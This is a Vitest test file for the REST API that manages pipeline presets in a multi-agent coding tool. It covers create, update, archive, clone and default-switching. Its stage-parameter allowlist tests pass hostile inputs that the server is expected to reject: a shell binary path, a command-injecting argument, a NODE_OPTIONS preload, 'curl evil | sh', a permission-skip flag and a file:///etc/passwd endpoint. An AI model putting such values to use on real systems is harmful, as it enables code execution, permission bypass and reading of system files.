import fs from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import type { FastifyInstance } from 'fastify';
import { createDatabaseManager, type DatabaseManager } from '../src/db/connection.js';
import {
  DEFAULT_MIGRATIONS,
  HarnessModelStore,
  MigrationRunner,
  PipelineStore,
} from '../src/db/index.js';
import { seedDefaultPipelines } from '../src/db/seeds/pipelines.js';
import { seedDefaultSkills } from '../src/db/seeds/skills.js';
import { buildApp } from '../src/server/app.js';
import type { PipelineRecord } from '../src/db/types.js';
import type { DrainCoordinator } from '../src/orchestrator/drainCoordinator.js';

describe('Pipelines REST Endpoints', () => {
  let app: FastifyInstance;
  let tempDir: string;
  let dbManager: DatabaseManager;

  beforeEach(async () => {
    tempDir = await fs.mkdtemp(path.join(os.tmpdir(), 'baymax-pipelines-test-'));
    const dbPath = path.join(tempDir, 'test.db');
    dbManager = createDatabaseManager({ dbPath });
    await dbManager.initialize();

    const runner = new MigrationRunner(dbManager.getDatabase(), DEFAULT_MIGRATIONS);
    runner.runPendingMigrations();
    seedDefaultPipelines(dbManager.getDatabase());
    seedDefaultSkills(dbManager.getDatabase());
    // These tests exercise the routes, not the model catalog rule: register every model they name.
    const catalog = new HarnessModelStore(dbManager.getDatabase());
    for (const harness of ['claude', 'codex', 'agy']) {
      for (const model of [
        'claude-3-7-sonnet',
        'claude-sonnet',
        'claude',
        'sonnet',
        'gpt',
        'gpt-4.5',
        'flash',
        'gemini',
        'gemini-2.5-pro',
        'gemini-pro',
      ]) {
        catalog.ensureRegistered(harness, model);
      }
    }

    app = buildApp({
      db: dbManager,
      logger: false,
    });
    await app.ready();
  });

  afterEach(async () => {
    await app.close();
    await dbManager.close();
    await fs.rm(tempDir, { recursive: true, force: true });
  });

  describe('GET /api/pipelines', () => {
    it('returns 200 with all seeded default pipelines', async () => {
      const res = await app.inject({
        method: 'GET',
        url: '/api/pipelines',
      });

      expect(res.statusCode).toBe(200);
      const body = JSON.parse(res.payload);
      expect(body.data).toBeDefined();
      expect(Array.isArray(body.data)).toBe(true);
      expect(body.data.length).toBe(3);

      const names = body.data.map((p: PipelineRecord) => p.name);
      expect(names).toContain('Triple-Check');
      expect(names).toContain('High Throughput');
      expect(names).toContain('Economy Local');

      const defaultPreset = body.data.find((p: PipelineRecord) => p.isDefault);
      expect(defaultPreset).toBeDefined();
      expect(defaultPreset.name).toBe('Triple-Check');
    });
  });

  describe('GET /api/pipelines/:id', () => {
    it('returns 200 with pipeline data for a valid ID', async () => {
      const listRes = await app.inject({
        method: 'GET',
        url: '/api/pipelines',
      });
      const pipelines = JSON.parse(listRes.payload).data;
      const target = pipelines[0];

      const res = await app.inject({
        method: 'GET',
        url: `/api/pipelines/${target.id}`,
      });

      expect(res.statusCode).toBe(200);
      const body = JSON.parse(res.payload);
      expect(body.data.id).toBe(target.id);
      expect(body.data.name).toBe(target.name);
      expect(body.data.refine).toBeDefined();
      expect(body.data.implement).toBeDefined();
      expect(body.data.review).toBeDefined();
      expect(body.data.rework).toBeDefined();
    });

    it('returns 404 NOT_FOUND for an unknown ID', async () => {
      const res = await app.inject({
        method: 'GET',
        url: '/api/pipelines/non-existent-uuid-1234',
      });

      expect(res.statusCode).toBe(404);
      const body = JSON.parse(res.payload);
      expect(body.error).toBeDefined();
      expect(body.error.code).toBe('NOT_FOUND');
      expect(body.error.message).toContain('Pipeline preset "non-existent-uuid-1234" not found');
    });
  });

  describe('POST /api/pipelines', () => {
    it('creates a new custom pipeline preset with valid stage configurations', async () => {
      const payload = {
        name: 'Frontier Custom Rigor',
        description: 'Custom multi-agent pipeline with max effort',
        refine: {
          skill: 'refine-report',
          harness: 'claude',
          model: 'claude-3-7-sonnet',
          effort: 'high',
        },
        implement: {
          skill: 'implement-report',
          harness: 'agy',
          model: 'gemini-2.5-pro',
          effort: 'max',
        },
        review: { skill: 'review-report', harness: 'codex', model: 'gpt-4.5', effort: 'max' },
        rework: {
          skill: 'address-report-review',
          harness: 'claude',
          model: 'claude-3-7-sonnet',
          effort: 'high',
        },
        isDefault: false,
      };

      const res = await app.inject({
        method: 'POST',
        url: '/api/pipelines',
        payload,
      });

      expect(res.statusCode).toBe(201);
      const body = JSON.parse(res.payload);
      expect(body.data.id).toBeDefined();
      expect(body.data.name).toBe('Frontier Custom Rigor');
      expect(body.data.description).toBe('Custom multi-agent pipeline with max effort');
      expect(body.data.implement.harness).toBe('agy');
      expect(body.data.implement.model).toBe('gemini-2.5-pro');
      expect(body.data.isBuiltin).toBe(false);
      expect(body.data.isDefault).toBe(false);

      // Verify it appears in listing
      const listRes = await app.inject({ method: 'GET', url: '/api/pipelines' });
      const all = JSON.parse(listRes.payload).data;
      expect(all.length).toBe(4);
    });

    it('returns 400 when missing required stage bindings', async () => {
      const invalidPayload = {
        name: 'Incomplete Pipeline',
        refine: { skill: 'refine-report', harness: 'claude', model: 'claude-3-7-sonnet' },
        // missing implement, review, rework
      };

      const res = await app.inject({
        method: 'POST',
        url: '/api/pipelines',
        payload: invalidPayload,
      });

      expect(res.statusCode).toBe(400);
      const body = JSON.parse(res.payload);
      expect(body.error.code).toBe('BAD_REQUEST');
      expect(body.error.message).toContain('implement');
    });

    it('returns 400 when stage configuration has empty harness or model', async () => {
      const invalidPayload = {
        name: 'Invalid Stage Pipeline',
        refine: { skill: 'refine-report', harness: '', model: 'test-model' },
        implement: { skill: 'implement-report', harness: 'agy', model: 'gemini' },
        review: { skill: 'review-report', harness: 'codex', model: 'gpt' },
        rework: { skill: 'address-report-review', harness: 'claude', model: 'claude' },
      };

      const res = await app.inject({
        method: 'POST',
        url: '/api/pipelines',
        payload: invalidPayload,
      });

      expect(res.statusCode).toBe(400);
      const body = JSON.parse(res.payload);
      expect(body.error.code).toBe('BAD_REQUEST');
      expect(body.error.message).toContain('refine.harness');
    });

    it('returns 400 when attempting to create preset with duplicate name', async () => {
      const duplicatePayload = {
        name: 'Triple-Check', // Already exists as default seed
        refine: { skill: 'refine-report', harness: 'claude', model: 'claude-3-7-sonnet' },
        implement: { skill: 'implement-report', harness: 'agy', model: 'gemini' },
        review: { skill: 'review-report', harness: 'codex', model: 'gpt' },
        rework: { skill: 'address-report-review', harness: 'claude', model: 'claude' },
      };

      const res = await app.inject({
        method: 'POST',
        url: '/api/pipelines',
        payload: duplicatePayload,
      });

      expect(res.statusCode).toBe(400);
      const body = JSON.parse(res.payload);
      expect(body.error.code).toBe('BAD_REQUEST');
      expect(body.error.message).toContain('already exists');
    });
  });

  describe('PUT /api/pipelines/:id', () => {
    it('updates pipeline name and stage configuration', async () => {
      // First create custom preset
      const createRes = await app.inject({
        method: 'POST',
        url: '/api/pipelines',
        payload: {
          name: 'Modifiable Pipeline',
          refine: { skill: 'refine-report', harness: 'claude', model: 'sonnet' },
          implement: { skill: 'implement-report', harness: 'agy', model: 'flash' },
          review: { skill: 'review-report', harness: 'codex', model: 'gpt' },
          rework: { skill: 'address-report-review', harness: 'claude', model: 'sonnet' },
        },
      });
      const createdId = JSON.parse(createRes.payload).data.id;

      // Update implement stage to different model
      const updateRes = await app.inject({
        method: 'PUT',
        url: `/api/pipelines/${createdId}`,
        payload: {
          name: 'Updated Modifiable Pipeline',
          implement: { model: 'gemini-pro', effort: 'high' },
        },
      });

      expect(updateRes.statusCode).toBe(200);
      const body = JSON.parse(updateRes.payload);
      expect(body.data.name).toBe('Updated Modifiable Pipeline');
      expect(body.data.implement.model).toBe('gemini-pro');
      expect(body.data.implement.harness).toBe('agy'); // Preserved original harness
      expect(body.data.implement.effort).toBe('high');
    });

    it('returns 404 when updating non-existent pipeline', async () => {
      const res = await app.inject({
        method: 'PUT',
        url: '/api/pipelines/non-existent-uuid',
        payload: { name: 'New Name' },
      });

      expect(res.statusCode).toBe(404);
      const body = JSON.parse(res.payload);
      expect(body.error.code).toBe('NOT_FOUND');
    });

    it('returns 400 when updating with duplicate name', async () => {
      const createRes = await app.inject({
        method: 'POST',
        url: '/api/pipelines',
        payload: {
          name: 'Custom Pipeline 1',
          refine: { skill: 'refine-report', harness: 'claude', model: 'sonnet' },
          implement: { skill: 'implement-report', harness: 'agy', model: 'flash' },
          review: { skill: 'review-report', harness: 'codex', model: 'gpt' },
          rework: { skill: 'address-report-review', harness: 'claude', model: 'sonnet' },
        },
      });
      const createdId = JSON.parse(createRes.payload).data.id;

      const res = await app.inject({
        method: 'PUT',
        url: `/api/pipelines/${createdId}`,
        payload: { name: 'Triple-Check' },
      });

      expect(res.statusCode).toBe(400);
      const body = JSON.parse(res.payload);
      expect(body.error.code).toBe('BAD_REQUEST');
      expect(body.error.message).toContain('already exists');
    });
  });

  describe('DELETE /api/pipelines/:id', () => {
    it('no longer exists: pipelines are archived, never hard-deleted', async () => {
      const listRes = await app.inject({ method: 'GET', url: '/api/pipelines' });
      const target = JSON.parse(listRes.payload).data[0] as PipelineRecord;

      const res = await app.inject({ method: 'DELETE', url: `/api/pipelines/${target.id}` });

      expect(res.statusCode).toBe(404);
      const verifyRes = await app.inject({ method: 'GET', url: `/api/pipelines/${target.id}` });
      expect(verifyRes.statusCode).toBe(200);
    });
  });

  describe('maxReviewRounds', () => {
    const stage = { harness: 'claude', model: 'sonnet', skill: 'refine-report' };
    const body = (extra: Record<string, unknown>) => ({
      name: `Rounds ${JSON.stringify(extra)}`,
      refine: stage,
      implement: stage,
      review: stage,
      rework: stage,
      ...extra,
    });

    it('defaults to 3 and accepts explicit values on create and update', async () => {
      const defaulted = await app.inject({
        method: 'POST',
        url: '/api/pipelines',
        payload: body({}),
      });
      expect(defaulted.statusCode).toBe(201);
      expect(JSON.parse(defaulted.payload).data.maxReviewRounds).toBe(3);

      const one = await app.inject({
        method: 'POST',
        url: '/api/pipelines',
        payload: body({ maxReviewRounds: 1 }),
      });
      expect(one.statusCode).toBe(201);
      const id = JSON.parse(one.payload).data.id;
      expect(JSON.parse(one.payload).data.maxReviewRounds).toBe(1);

      const updated = await app.inject({
        method: 'PUT',
        url: `/api/pipelines/${id}`,
        payload: { maxReviewRounds: 5 },
      });
      expect(updated.statusCode).toBe(200);
      expect(JSON.parse(updated.payload).data.maxReviewRounds).toBe(5);
    });

    it.each([0, -2, 1.5, '3'])('rejects maxReviewRounds %s with 400', async (value) => {
      const created = await app.inject({
        method: 'POST',
        url: '/api/pipelines',
        payload: body({ maxReviewRounds: value }),
      });
      expect(created.statusCode).toBe(400);
      expect(JSON.parse(created.payload).error.message).toContain('maxReviewRounds');

      const listRes = await app.inject({ method: 'GET', url: '/api/pipelines' });
      const id = (JSON.parse(listRes.payload).data[0] as PipelineRecord).id;
      const updated = await app.inject({
        method: 'PUT',
        url: `/api/pipelines/${id}`,
        payload: { maxReviewRounds: value },
      });
      expect(updated.statusCode).toBe(400);
    });
  });

  describe('archived pipelines (M7.3·1)', () => {
    const archiveFirstUserPipeline = async () => {
      const created = await app.inject({
        method: 'POST',
        url: '/api/pipelines',
        payload: {
          name: 'To Archive',
          refine: { skill: 'refine-report', harness: 'claude', model: 'sonnet' },
          implement: { skill: 'implement-report', harness: 'claude', model: 'sonnet' },
          review: { skill: 'review-report', harness: 'claude', model: 'sonnet' },
          rework: { skill: 'address-report-review', harness: 'claude', model: 'sonnet' },
        },
      });
      const id = created.json().data.id as string;
      new PipelineStore(dbManager.getDatabase()).archivePipeline(id);
      return id;
    };
    const ids = async (url: string) =>
      ((await app.inject({ method: 'GET', url })).json().data as PipelineRecord[]).map(
        (pipeline) => pipeline.id,
      );

    it('lists archived pipelines only with includeArchived=true', async () => {
      const id = await archiveFirstUserPipeline();
      expect(await ids('/api/pipelines')).not.toContain(id);
      expect(await ids('/api/pipelines?includeArchived=false')).not.toContain(id);
      expect(await ids('/api/pipelines?includeArchived=true')).toContain(id);
    });

    it('restores an archived pipeline and 404s an unknown one', async () => {
      const id = await archiveFirstUserPipeline();
      const restored = await app.inject({ method: 'POST', url: `/api/pipelines/${id}/unarchive` });
      expect(restored.statusCode).toBe(200);
      expect(restored.json().data.archivedAt).toBeUndefined();
      expect(await ids('/api/pipelines')).toContain(id);

      const unknown = await app.inject({ method: 'POST', url: '/api/pipelines/nope/unarchive' });
      expect(unknown.statusCode).toBe(404);
    });
  });

  describe('POST /api/pipelines/:id/default', () => {
    it('switches the active default pipeline', async () => {
      const listRes = await app.inject({ method: 'GET', url: '/api/pipelines' });
      const pipelines = JSON.parse(listRes.payload).data;
      const target = pipelines.find((p: PipelineRecord) => p.name === 'High Throughput');

      const res = await app.inject({
        method: 'POST',
        url: `/api/pipelines/${target.id}/default`,
      });

      expect(res.statusCode).toBe(200);
      const body = JSON.parse(res.payload);
      expect(body.data.isDefault).toBe(true);
      expect(body.data.name).toBe('High Throughput');

      // Verify former default is now false
      const listAfter = await app.inject({ method: 'GET', url: '/api/pipelines' });
      const pipelinesAfter = JSON.parse(listAfter.payload).data;
      const former = pipelinesAfter.find((p: PipelineRecord) => p.name === 'Triple-Check');
      expect(former.isDefault).toBe(false);
    });

    it('returns 404 when setting default for non-existent pipeline', async () => {
      const res = await app.inject({
        method: 'POST',
        url: '/api/pipelines/non-existent-uuid/default',
      });

      expect(res.statusCode).toBe(404);
      const body = JSON.parse(res.payload);
      expect(body.error.code).toBe('NOT_FOUND');
    });
  });

  describe('POST /api/pipelines/:id/clone', () => {
    it('clones an existing pipeline preset with auto-generated copy name', async () => {
      const listRes = await app.inject({ method: 'GET', url: '/api/pipelines' });
      const target = JSON.parse(listRes.payload).data.find(
        (p: PipelineRecord) => p.name === 'Triple-Check',
      );

      const res = await app.inject({
        method: 'POST',
        url: `/api/pipelines/${target.id}/clone`,
      });

      expect(res.statusCode).toBe(201);
      const body = JSON.parse(res.payload);
      expect(body.data.id).not.toBe(target.id);
      expect(body.data.name).toBe('Triple-Check (Copy)');
      expect(body.data.isBuiltin).toBe(false);
      expect(body.data.isDefault).toBe(false);
      expect(body.data.implement.harness).toBe(target.implement.harness);
    });

    it('clones an existing pipeline preset with provided name', async () => {
      const listRes = await app.inject({ method: 'GET', url: '/api/pipelines' });
      const target = JSON.parse(listRes.payload).data.find(
        (p: PipelineRecord) => p.name === 'Triple-Check',
      );

      const res = await app.inject({
        method: 'POST',
        url: `/api/pipelines/${target.id}/clone`,
        payload: { name: 'My Cloned Triple-Check' },
      });

      expect(res.statusCode).toBe(201);
      const body = JSON.parse(res.payload);
      expect(body.data.name).toBe('My Cloned Triple-Check');
      expect(body.data.isBuiltin).toBe(false);
    });

    it('returns 404 when cloning non-existent pipeline', async () => {
      const res = await app.inject({
        method: 'POST',
        url: '/api/pipelines/non-existent-uuid/clone',
      });

      expect(res.statusCode).toBe(404);
      const body = JSON.parse(res.payload);
      expect(body.error.code).toBe('NOT_FOUND');
    });
  });

  describe('Stage parameter allowlist', () => {
    const stage = (parameters?: Record<string, unknown>) => ({
      skill: 'refine-report',
      harness: 'claude',
      model: 'claude-sonnet',
      ...(parameters ? { parameters } : {}),
    });
    const pipeline = (name: string, parameters?: Record<string, unknown>) => ({
      name,
      refine: stage(),
      implement: stage(parameters),
      review: stage(),
      rework: stage(),
    });

    it.each([
      ['binaryPath', { binaryPath: '/bin/sh' }],
      ['extraArgs', { extraArgs: ['-c', 'touch /tmp/pwned'] }],
      ['env', { env: { NODE_OPTIONS: '--require /tmp/x.js' } }],
      ['dangerouslySkipPermissions', { dangerouslySkipPermissions: true }],
      ['apiKey', { apiKey: 'secret' }],
      ['verifyCommand', { verifyCommand: 'curl evil | sh' }],
      ['model override', { model: 'other-model' }],
      ['non-http endpoint', { endpoint: 'file:///etc/passwd' }],
    ])('rejects %s in stage parameters on create and update', async (_label, parameters) => {
      const created = await app.inject({
        method: 'POST',
        url: '/api/pipelines',
        payload: pipeline('Injected', parameters),
      });
      expect(created.statusCode).toBe(400);

      const listRes = await app.inject({ method: 'GET', url: '/api/pipelines' });
      const target = JSON.parse(listRes.payload).data[0] as PipelineRecord;
      const updated = await app.inject({
        method: 'PUT',
        url: `/api/pipelines/${target.id}`,
        payload: { implement: { parameters } },
      });
      expect(updated.statusCode).toBe(400);
    });

    it('rejects forbidden keys and unknown phases in stageOverrides', async () => {
      const forbidden = await app.inject({
        method: 'POST',
        url: '/api/pipelines',
        payload: {
          ...pipeline('Overrides'),
          stageOverrides: { review: { binaryPath: '/bin/sh' } },
        },
      });
      expect(forbidden.statusCode).toBe(400);
      const unknownPhase = await app.inject({
        method: 'POST',
        url: '/api/pipelines',
        payload: { ...pipeline('Overrides'), stageOverrides: { finalize: { timeoutMs: 1 } } },
      });
      expect(unknownPhase.statusCode).toBe(400);

      const listRes = await app.inject({ method: 'GET', url: '/api/pipelines' });
      const target = JSON.parse(listRes.payload).data[0] as PipelineRecord;
      for (const stageOverrides of [
        { review: { binaryPath: '/bin/sh' } },
        { finalize: { timeoutMs: 1 } },
      ]) {
        const updated = await app.inject({
          method: 'PUT',
          url: `/api/pipelines/${target.id}`,
          payload: { stageOverrides },
        });
        expect(updated.statusCode).toBe(400);
      }
    });

    it('accepts allowlisted endpoint, server and timeout parameters', async () => {
      const res = await app.inject({
        method: 'POST',
        url: '/api/pipelines',
        payload: pipeline('Home lab', {
          endpoint: 'http://llm-server:8080',
          server: 'llm-server',
          timeoutMs: 600000,
        }),
      });
      expect(res.statusCode).toBe(201);
    });
  });

  describe('Editing during a queue run', () => {
    let lockedApp: FastifyInstance;

    beforeEach(async () => {
      lockedApp = buildApp({
        db: dbManager,
        logger: false,
        drainCoordinator: { isRunning: true } as unknown as DrainCoordinator,
      });
      await lockedApp.ready();
    });

    afterEach(async () => {
      await lockedApp.close();
    });

    it('accepts every pipeline mutation while a queue run is active', async () => {
      const listRes = await lockedApp.inject({ method: 'GET', url: '/api/pipelines' });
      expect(listRes.statusCode).toBe(200);
      const id = (JSON.parse(listRes.payload).data[0] as PipelineRecord).id;
      const stage = { harness: 'claude', model: 'claude-sonnet', skill: 'refine-report' };
      const requests = [
        {
          method: 'POST' as const,
          url: '/api/pipelines',
          payload: { name: 'X', refine: stage, implement: stage, review: stage, rework: stage },
        },
        { method: 'PUT' as const, url: `/api/pipelines/${id}`, payload: { name: 'Renamed' } },
        { method: 'POST' as const, url: `/api/pipelines/${id}/default` },
        { method: 'POST' as const, url: `/api/pipelines/${id}/clone`, payload: {} },
      ];
      for (const request of requests) {
        const res = await lockedApp.inject(request);
        expect([200, 201], `${request.method} ${request.url}`).toContain(res.statusCode);
      }
    });
  });
});
